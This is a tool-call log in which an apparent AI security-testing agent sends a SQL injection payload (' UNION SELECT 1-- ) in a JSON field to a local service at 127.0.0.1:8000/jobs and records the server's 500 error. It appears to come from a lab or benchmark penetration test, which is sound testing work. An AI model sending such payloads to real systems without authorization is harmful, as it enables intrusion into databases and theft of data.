# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-1
- **Call ID**: 3EQblZNGXIEmZR9ev47JfKPlBaH

## Parameters

Parameter generation took **7.89s**

### Raw AI Response

``````````
{
  "@action": "call-tool",
  "tool": "do_http_request",
  "params": {
    "url": "http://127.0.0.1:8000/jobs",
    "method": "POST",
    "content-type": "application/json",
    "show-request": "yes",
    "timeout": 10
  }
}
<|TOOL_PARAM_body_G7LFn|>
{"job_type": "' UNION SELECT 1-- "}
<|TOOL_PARAM_body_END_G7LFn|>
``````````

### Parsed Parameters (YAML)

``````````yaml
body: '{"job_type": "'' UNION SELECT 1-- "}'
content-type: application/json
https: auto
method: POST
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:8000/jobs
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:8000/jobs)
[info] request packet (261 bytes):
POST /jobs HTTP/1.1
Host: 127.0.0.1:8000
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 35

{"job_type": "' UNION SELECT 1-- "}
[info] remote 127.0.0.1:8000 is open
[info] dns: 198ns, connect: 718.219µs, server: 2.939267ms, total: 4.190029ms
[info] response: HTTP/1.1 500 Internal Server Error (body size: 21)
[info] request packet [size:261] saved to /home/djx/yakit-projects/temp/http-request-1156835063.txt
[info] response packet [size:174] saved to /home/djx/yakit-projects/temp/http-response-227894868.txt
[info] response packet (174 bytes):
HTTP/1.1 500 Internal Server Error
date: Sat, 30 May 2026 04:05:04 GMT
server: uvicorn
content-type: text/plain; charset=utf-8
Content-Length: 21

Internal Server Error
``````````

## STDERR

(empty)
